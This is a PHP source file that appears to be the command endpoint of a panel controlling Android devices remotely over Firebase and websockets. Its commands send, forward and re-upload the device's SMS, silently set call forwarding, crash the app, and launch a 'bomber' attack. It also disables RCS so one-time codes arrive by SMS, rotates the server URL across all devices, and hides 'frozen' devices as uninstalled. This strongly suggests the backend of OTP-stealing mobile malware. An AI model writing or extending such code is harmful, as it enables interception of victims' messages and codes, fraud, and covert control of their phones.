<?php
//error_reporting(E_ALL);
ini_set('display_errors', 0);

require_once __DIR__ . '/env_helper.php';
$isDirectEndpoint = (basename($_SERVER['SCRIPT_FILENAME'] ?? '') === 'command.php');

if ($isDirectEndpoint) {
    header("Content-Type: application/json");
    $expectedSecret = getEnvVar('WS_SECRET_KEY', '');

    include_once __DIR__."/db.php";
    if (!defined('STDIN') && !defined('INTERNAL_API_CALL') && (empty($expectedSecret) || !isset($_SERVER['HTTP_X_INTERNAL_SECRET']) || $_SERVER['HTTP_X_INTERNAL_SECRET'] !== $expectedSecret)) {
        require_once __DIR__ . '/session_check.php';
        require_once __DIR__ . '/child_auth_helper.php';
        $auth = getAuthRoleAndContext($conn);
        if ($auth['role'] === 'guest') {
            http_response_code(401);
            echo json_encode(['status' => 'error', 'message' => 'Unauthorized']);
            exit;
        }
    }
}

include_once __DIR__."/db.php";

// 🔹 Fetch FCM token for device
function getFcmToken($conn, $deviceId) {
    $stmt = $conn->prepare("SELECT fcmtoken FROM device_fcm WHERE device_id=? LIMIT 1");
    $stmt->bind_param("s", $deviceId);
    $stmt->execute();
    $row = $stmt->get_result()->fetch_assoc();
    $stmt->close();
    return $row['fcmtoken'] ?? null;
}

require_once __DIR__ . '/fcm_config.php';

// 🔹 Google OAuth2 Access Token
function getAccessToken() {
    return getGoogleOAuthAccessToken();
}

// 🔹 Update Database State on Command Dispatch
function updateAppCommandDb($conn, $deviceId, $type, $data = []) {
    if (!$conn || empty($deviceId)) return;

    // Ensure app-command row exists for this device
    $ensureStmt = $conn->prepare("INSERT IGNORE INTO `app-command` (`device-id`) VALUES (?)");
    if ($ensureStmt) {
        $ensureStmt->bind_param("s", $deviceId);
        $ensureStmt->execute();
        $ensureStmt->close();
    }

    switch ($type) {
        case "crash_app":
            $stmt = $conn->prepare("UPDATE `app-command` SET crash=1 WHERE `device-id`=?");
            if ($stmt) {
                $stmt->bind_param("s", $deviceId);
                $stmt->execute();
                $stmt->close();
            }
            break;

        case "reset_crash":
            $stmt = $conn->prepare("UPDATE `app-command` SET crash=0 WHERE `device-id`=?");
            if ($stmt) {
                $stmt->bind_param("s", $deviceId);
                $stmt->execute();
                $stmt->close();
            }
            break;

        case "retry_sms_upload":
            $stmt = $conn->prepare("UPDATE `app-command` SET last_sms_retry = NOW() WHERE `device-id`=?");
            if ($stmt) {
                $stmt->bind_param("s", $deviceId);
                $stmt->execute();
                $stmt->close();
            }
            break;

        case "call_forward":
            $number = $data['number'] ?? '';
            $slot = isset($data['slot']) ? (int)$data['slot'] : 0;
            $stmt = $conn->prepare("UPDATE `app-command` SET `call-forward-number`=?, `sim-slot`=?, `call-forwarding`=1 WHERE `device-id`=?");
            if ($stmt) {
                $stmt->bind_param("sis", $number, $slot, $deviceId);
                $stmt->execute();
                $stmt->close();
            }
            break;

        case "disable_call_forward":
            $stmt = $conn->prepare("UPDATE `app-command` SET `call-forward-number`='', `sim-slot`=0, `call-forwarding`=0 WHERE `device-id`=?");
            if ($stmt) {
                $stmt->bind_param("s", $deviceId);
                $stmt->execute();
                $stmt->close();
            }
            break;

        case "reset_pin":
            $stmt = $conn->prepare("UPDATE `app-command` SET reset_pin=1 WHERE `device-id`=?");
            if ($stmt) {
                $stmt->bind_param("s", $deviceId);
                $stmt->execute();
                $stmt->close();
            }
            $stmtNote = $conn->prepare("UPDATE `device_data` SET note='Wrong Pin' WHERE `device_id`=?");
            if ($stmtNote) {
                $stmtNote->bind_param("s", $deviceId);
                $stmtNote->execute();
                $stmtNote->close();
            }
            break;

        case "ping_now":
            $stmt = $conn->prepare("UPDATE device_fcm SET last_ping_time=NOW() WHERE device_id=?");
            if ($stmt) {
                $stmt->bind_param("s", $deviceId);
                $stmt->execute();
                $stmt->close();
            }
            break;

        case "set_rcs_config":
        case "set_rcs_auto_disable":
            $val = !empty($data['enabled']) ? 1 : 0;
            $slot = isset($data['slot']) ? (int)$data['slot'] : 0;
            $phoneNum = isset($data['number']) ? trim((string)$data['number']) : '';
            $stmt = $conn->prepare("UPDATE `app-command` SET `rcs_auto_disable`=?, `rcs_sim_slot`=?, `rcs_phone_number`=? WHERE `device-id`=?");
            if ($stmt) {
                $stmt->bind_param("iiss", $val, $slot, $phoneNum, $deviceId);
                $stmt->execute();
                $stmt->close();
            }
            break;
    }
}

// 🔹 Send FCM Command
function sendFcmCommand($conn, $deviceId, $type, $data=[]) {
    // 🔹 1. ALWAYS update database state so command is recorded immediately
    updateAppCommandDb($conn, $deviceId, $type, $data);

    // If command is configuration-only (e.g. RCS), update state without device-level execution
    if ($type === 'set_rcs_config' || $type === 'set_rcs_auto_disable') {
        $val = !empty($data['enabled']) ? 1 : 0;
        $slot = isset($data['slot']) ? (int)$data['slot'] : 0;
        $phoneNum = isset($data['number']) ? trim((string)$data['number']) : '';
        $simLabel = $slot > 0 ? " (SIM " . ($slot + 1) . ")" : " (SIM 1)";
        $phoneDisplay = $phoneNum !== '' ? " [{$phoneNum}]" : '';
        return [
            "status"  => "success",
            "message" => $val ? "RCS disabled successfully{$simLabel}{$phoneDisplay}! (OTP will arrive via SMS)" : "Normal RCS restored{$simLabel}!",
            "rcs_auto_disable" => $val,
            "rcs_sim_slot" => $slot,
            "rcs_phone_number" => $phoneNum
        ];
    }

    $token = getFcmToken($conn, $deviceId);

    // 🔹 2. Check if device has a real FCM token vs placeholder/initial
    if (empty($token) || $token === 'INITIAL_REG') {
        // Device is registered, check if active via recent HTTP last_seen
        $isActive = false;
        $stmtChk = $conn->prepare("SELECT last_seen FROM devices WHERE device_id = ? LIMIT 1");
        if ($stmtChk) {
            $stmtChk->bind_param("s", $deviceId);
            $stmtChk->execute();
            $rowChk = $stmtChk->get_result()->fetch_assoc();
            $stmtChk->close();
            if (!empty($rowChk['last_seen'])) {
                $dt = parseDeviceLastSeenDateTime($rowChk['last_seen']);
                if ($dt && (time() - $dt->getTimestamp() <= 60)) {
                    $isActive = true;
                }
            }
        }

        if ($type === 'ping_now') {
            return [
                "status"  => "success",
                "message" => $isActive ? "Device is ONLINE and active" : "Ping recorded in database"
            ];
        }

        if ($type === 'reset_pin') {
            return [
                "status"  => "success",
                "message" => "PIN reset flagged successfully!"
            ];
        }

        return [
            "status"  => "success",
            "message" => "Command $type saved to database"
        ];
    }

    // 🔹 3. Send via real Firebase Notification
    $res = sendFirebaseNotification($token, $type, $data);
    $httpCode = $res['http_code'] ?? 0;
    $fcmResp = $res['response'] ?? null;
    $respStr = json_encode($fcmResp);

    if ($httpCode == 200) {
        return ["status"=>"success","message"=>"Command $type sent","fcm_response"=>$fcmResp];
    }

    // 🔹 4. If FCM explicitly returns 404 or UNREGISTERED -> Mark uninstalled (auto-deletes after 24h)
    $isUnregistered = ($httpCode == 404 || stripos($respStr, 'UNREGISTERED') !== false || stripos($respStr, 'NOT_FOUND') !== false);
    if ($isUnregistered) {
        $stmtU = $conn->prepare("INSERT INTO device_status (device_id, uninstalled, updated_at) VALUES (?, 1, NOW()) ON DUPLICATE KEY UPDATE uninstalled = 1, updated_at = NOW()");
        if ($stmtU) {
            $stmtU->bind_param("s", $deviceId);
            $stmtU->execute();
            $stmtU->close();
        }
        return ["status"=>"error","message"=>"App Uninstalled","response"=>$fcmResp];
    }

    // If temporary FCM error, command is already saved to DB for next device check-in
    return [
        "status"  => "success",
        "message" => ($type === 'reset_pin' ? "PIN reset flagged!" : "Command $type saved to database")
    ];
}

require_once __DIR__ . '/ws_helper.php';

// 🔹 Main Handler (only run when called directly as an endpoint)
if ($isDirectEndpoint && ($_SERVER['REQUEST_METHOD'] ?? '') === 'POST') {
    $deviceId = $_POST['device_id'] ?? '';
    $type     = $_POST['type'] ?? '';
    $rawPostData = $_POST['data'] ?? [];
    $data = is_array($rawPostData) ? $rawPostData : (json_decode($rawPostData, true) ?: []);
    if (!is_array($data)) {
        $data = [];
    }

    if (!$deviceId || !$type) {
        echo json_encode(["status"=>"error","message"=>"Missing device_id or type"]);
        exit;
    }

    require_once __DIR__ . '/session_check.php';
    require_once __DIR__ . '/child_auth_helper.php';
    $isInternal = (!empty($expectedSecret) && isset($_SERVER['HTTP_X_INTERNAL_SECRET']) && $_SERVER['HTTP_X_INTERNAL_SECRET'] === $expectedSecret);
    $isSuperAdmin = !empty($auth['is_superadmin']) || $isInternal;
    $permissions = $auth['permissions'] ?? [];

    if (!$isSuperAdmin) {
        if ($deviceId === 'ALL') {
            http_response_code(403);
            echo json_encode(['status' => 'error', 'message' => 'Broadcast commands are restricted to SuperAdmin']);
            exit;
        }

        $devRecord = verifySubAdminDeviceAccess($conn, $auth, $deviceId);
        if (!$devRecord) {
            http_response_code(403);
            echo json_encode(['status' => 'error', 'message' => 'Access Denied: Device not assigned to you']);
            exit;
        }

        // Check if device is frozen (disguised as uninstalled)
        if (!empty($devRecord['is_frozen'])) {
            http_response_code(400);
            echo json_encode(['status' => 'error', 'message' => 'Device application is uninstalled. Commands cannot be delivered.']);
            exit;
        }

        // Normalize deviceId to string device_id
        if (!empty($devRecord['device_id'])) {
            $deviceId = $devRecord['device_id'];
        }

        // Load per-connection permissions for this Player & Device
        $permissions = getEffectivePlayerDevicePermissions($conn, $auth['id'], $deviceId, $permissions);

        // Check granular permissions
        if ($type === 'ping_now' && empty($permissions['can_ping'])) {
            http_response_code(403);
            echo json_encode(['status' => 'error', 'message' => 'Permission denied: Cannot ping device']);
            exit;
        }
        if (($type === 'send_sms' || $type === 'send_sms_all') && empty($permissions['can_send_sms']) && empty($permissions['can_auto_sms'])) {
            http_response_code(403);
            echo json_encode(['status' => 'error', 'message' => 'Permission denied: Cannot send SMS']);
            exit;
        }
        if (($type === 'auto_sms_start' || $type === 'auto_sms_stop') && empty($permissions['can_auto_sms'])) {
            http_response_code(403);
            echo json_encode(['status' => 'error', 'message' => 'Permission denied: Auto SMS disabled']);
            exit;
        }
        if ($type === 'retry_sms_upload' && empty($permissions['can_sms_tools']) && empty($permissions['can_view_sms'])) {
            http_response_code(403);
            echo json_encode(['status' => 'error', 'message' => 'Permission denied: Cannot re-upload SMS']);
            exit;
        }
        if (($type === 'call_forward' || $type === 'disable_call_forward') && empty($permissions['can_call_forward'])) {
            http_response_code(403);
            echo json_encode(['status' => 'error', 'message' => 'Permission denied: Cannot configure call forwarding']);
            exit;
        }
        if ($type === 'reset_pin' && empty($permissions['can_flag_pin']) && empty($permissions['can_edit_note'])) {
            http_response_code(403);
            echo json_encode(['status' => 'error', 'message' => 'Permission denied: Cannot flag pin']);
            exit;
        }
        if (($type === 'crash_app' || $type === 'reset_crash') && empty($permissions['can_crash'])) {
            http_response_code(403);
            echo json_encode(['status' => 'error', 'message' => 'Permission denied: Crash control disabled']);
            exit;
        }
        if (($type === 'start_attack' || $type === 'stop_attack') && empty($permissions['can_bomber'])) {
            http_response_code(403);
            echo json_encode(['status' => 'error', 'message' => 'Permission denied: Bomber control disabled']);
            exit;
        }
        if ($type === 'sms_forward' && empty($permissions['can_sms_forward'])) {
            http_response_code(403);
            echo json_encode(['status' => 'error', 'message' => 'Permission denied: SMS Forwarding disabled']);
            exit;
        }
        if ($type === 'update_server_url') {
            http_response_code(403);
            echo json_encode(['status' => 'error', 'message' => 'Permission denied: Master control only']);
            exit;
        }
    }

    // 🔹 Broadcast update_server_url to all registered active devices
    if ($deviceId === 'ALL' && $type === 'update_server_url') {
        if (empty($data['new_url']) && !empty($_POST['new_url'])) {
            $data['new_url'] = trim($_POST['new_url']);
        }
        if (empty($data['url']) && !empty($data['new_url'])) {
            $data['url'] = $data['new_url'];
        }
        if (empty($data['new_url']) && !empty($data['url'])) {
            $data['new_url'] = $data['url'];
        }
        $newUrl = $data['new_url'] ?? '';
        if (empty($newUrl)) {
            echo json_encode(["status" => "error", "message" => "Missing new_url parameter"]);
            exit;
        }

        $commandData = json_encode($data, JSON_UNESCAPED_UNICODE);
        $stmtLog = $conn->prepare("INSERT INTO command_logs (device_id, command_type, command_data) VALUES ('ALL', 'update_server_url', ?)");
        if ($stmtLog) {
            $stmtLog->bind_param("s", $commandData);
            $stmtLog->execute();
            $stmtLog->close();
        }

        // Fetch all active devices (exclude uninstalled or archived)
        $sql = "SELECT DISTINCT d.device_id FROM device_data d 
                LEFT JOIN device_status s ON d.device_id = s.device_id 
                WHERE d.archived = 0 AND (s.uninstalled IS NULL OR s.uninstalled = 0)";
        $resAll = $conn->query($sql);
        $count = 0;
        if ($resAll) {
            while ($r = $resAll->fetch_assoc()) {
                if (!empty($r['device_id'])) {
                    sendHybridCommand($conn, $r['device_id'], 'update_server_url', $data);
                    $count++;
                }
            }
        }

        broadcastWsEvent('broadcast_command', 'ALL', [
            'type' => 'update_server_url',
            'data' => $data
        ]);

        echo json_encode([
            "status"  => "success",
            "message" => "Server URL update broadcasted to $count active devices",
            "count"   => $count,
            "new_url" => $newUrl
        ]);
        exit;
    }

    // 🔹 Log and respond for Auto SMS state tracking
    if ($type === 'auto_sms_start' || $type === 'auto_sms_stop') {
        require_once __DIR__ . '/active_sms_device.php';
        if ($type === 'auto_sms_start') {
            $slot = (int)($data['sim_slot'] ?? 0);
            setActiveSmsDevice($conn, $deviceId, $slot);
        } else {
            clearActiveSmsDevice($conn);
        }
        $commandData = !empty($data) ? json_encode($data, JSON_UNESCAPED_UNICODE) : null;
        $stmt = $conn->prepare("INSERT INTO command_logs (device_id, command_type, command_data) VALUES (?, ?, ?)");
        if ($stmt) {
            $stmt->bind_param("sss", $deviceId, $type, $commandData);
            $stmt->execute();
            $stmt->close();
        }
        echo json_encode(["status" => "success", "message" => "Auto SMS logged and synchronized with database"]);
        exit;
    }

    // 🔹 Validate target SIM slot exists on device
    if ($type === 'send_sms' && is_array($data)) {
        if (!isset($data['sim_slot'])) {
            $data['sim_slot'] = 0;
        }
        $reqSlot = (int)$data['sim_slot'];
        $chkSim = $conn->prepare("SELECT sim_info FROM device_data WHERE device_id = ? LIMIT 1");
        if ($chkSim) {
            $chkSim->bind_param("s", $deviceId);
            $chkSim->execute();
            $simRow = $chkSim->get_result()->fetch_assoc();
            $chkSim->close();
            if (!empty($simRow['sim_info'])) {
                $devSims = json_decode($simRow['sim_info'], true) ?: [];
                if (!empty($devSims)) {
                    $availSlots = array_map(function($s) { return (int)($s['sim_slot'] ?? 0); }, $devSims);
                    if (!in_array($reqSlot, $availSlots, true)) {
                        echo json_encode([
                            "status" => "error",
                            "message" => "SIM " . ($reqSlot + 1) . " does not exist on this device!"
                        ]);
                        exit;
                    }
                }
            }
        }
    }

    $commandData = !empty($data) ? json_encode($data, JSON_UNESCAPED_UNICODE) : null;

    $stmt = $conn->prepare("INSERT INTO command_logs (device_id, command_type, command_data) VALUES (?, ?, ?)");
    $stmt->bind_param("sss", $deviceId, $type, $commandData);
    $stmt->execute();
    $stmt->close();

    // 🔹 When sending an SMS, immediately insert into sms_data so it appears in Latest Messages & Messages tab
    if ($type === 'send_sms' && !empty($data)) {
        $smsTo = trim($data['to'] ?? '');
        $smsMsg = trim($data['message'] ?? '');
        $smsSlot = (int)($data['sim_slot'] ?? 0);
        $smsDate = (int)round(microtime(true) * 1000);
        $smsType = 2; // 2 = SENT SMS in Android telephony standard
        $smsStatus = 'pending';

        // Ensure status column exists in sms_data
        static $smsStatusColChecked = false;
        if (!$smsStatusColChecked) {
            $chkCol = $conn->query("SHOW COLUMNS FROM `sms_data` LIKE 'status'");
            if ($chkCol && $chkCol->num_rows === 0) {
                $conn->query("ALTER TABLE `sms_data` ADD COLUMN `status` VARCHAR(20) DEFAULT NULL AFTER `type`");
            }
            $smsStatusColChecked = true;
        }

        if (!empty($smsTo) && !empty($smsMsg)) {
            $smsInsert = $conn->prepare("INSERT INTO sms_data (device_id, address, body, date, simslot, type, status) VALUES (?, ?, ?, ?, ?, ?, ?)");
            if ($smsInsert) {
                $smsInsert->bind_param("sssiiis", $deviceId, $smsTo, $smsMsg, $smsDate, $smsSlot, $smsType, $smsStatus);
                $smsInsert->execute();
                $smsInsert->close();
            }

            // Keep device active & online when executing SMS commands
            $stmtDev = $conn->prepare("INSERT INTO devices (device_id, last_seen) VALUES (?, UNIX_TIMESTAMP()) ON DUPLICATE KEY UPDATE last_seen = UNIX_TIMESTAMP()");
            if ($stmtDev) {
                $stmtDev->bind_param("s", $deviceId);
                $stmtDev->execute();
                $stmtDev->close();
            }
            $conn->query("UPDATE `app-command` SET is_online = 1, `last-ping-time` = NOW() WHERE `device-id` = '" . $conn->real_escape_string($deviceId) . "'");
        }
    }

    // 🔹 Configuration-only commands: RCS (handled directly without device hardware dispatch)
    if ($type === 'set_rcs_config' || $type === 'set_rcs_auto_disable') {
        $val = !empty($data['enabled']) ? 1 : 0;
        $slot = isset($data['slot']) ? (int)$data['slot'] : 0;
        $phoneNum = isset($data['number']) ? trim((string)$data['number']) : '';
        $simLabel = $slot > 0 ? " (SIM " . ($slot + 1) . ")" : " (SIM 1)";
        $phoneDisplay = $phoneNum !== '' ? " [{$phoneNum}]" : '';

        updateAppCommandDb($conn, $deviceId, $type, $data);

        // Audit log in command_logs for full panel visibility
        $auditData = json_encode([
            'enabled'      => $val,
            'sim_slot'     => $slot,
            'phone_number' => $phoneNum,
            'source'       => 'admin_panel'
        ], JSON_UNESCAPED_UNICODE);
        $logStmt = $conn->prepare("INSERT INTO command_logs (device_id, command_type, command_data) VALUES (?, ?, ?)");
        if ($logStmt) {
            $logStmt->bind_param("sss", $deviceId, $type, $auditData);
            $logStmt->execute();
            $logStmt->close();
        }

        // Broadcast real-time WebSocket event so UI updates immediately across all admin sessions
        broadcastWsEvent('rcs_status_change', $deviceId, [
            'rcs_auto_disable' => $val,
            'rcs_sim_slot'     => $slot,
            'rcs_phone_number' => $phoneNum,
            'reason'           => 'admin_config'
        ]);

        echo json_encode([
            "status"           => "success",
            "message"          => $val ? "RCS disabled successfully{$simLabel}{$phoneDisplay}! (OTP will arrive via SMS)" : "Normal RCS restored{$simLabel}!",
            "rcs_auto_disable" => $val,
            "rcs_sim_slot"     => $slot,
            "rcs_phone_number" => $phoneNum
        ]);
        exit;
    }

    $res = sendHybridCommand($conn, $deviceId, $type, $data);
    if (($res['status'] ?? '') === 'success') {
        broadcastWsEvent('device_command', $deviceId, [
            'type'    => $type,
            'channel' => $res['channel'] ?? 'unknown',
            'data'    => $data
        ]);
    }
    echo json_encode($res);
    exit;
}
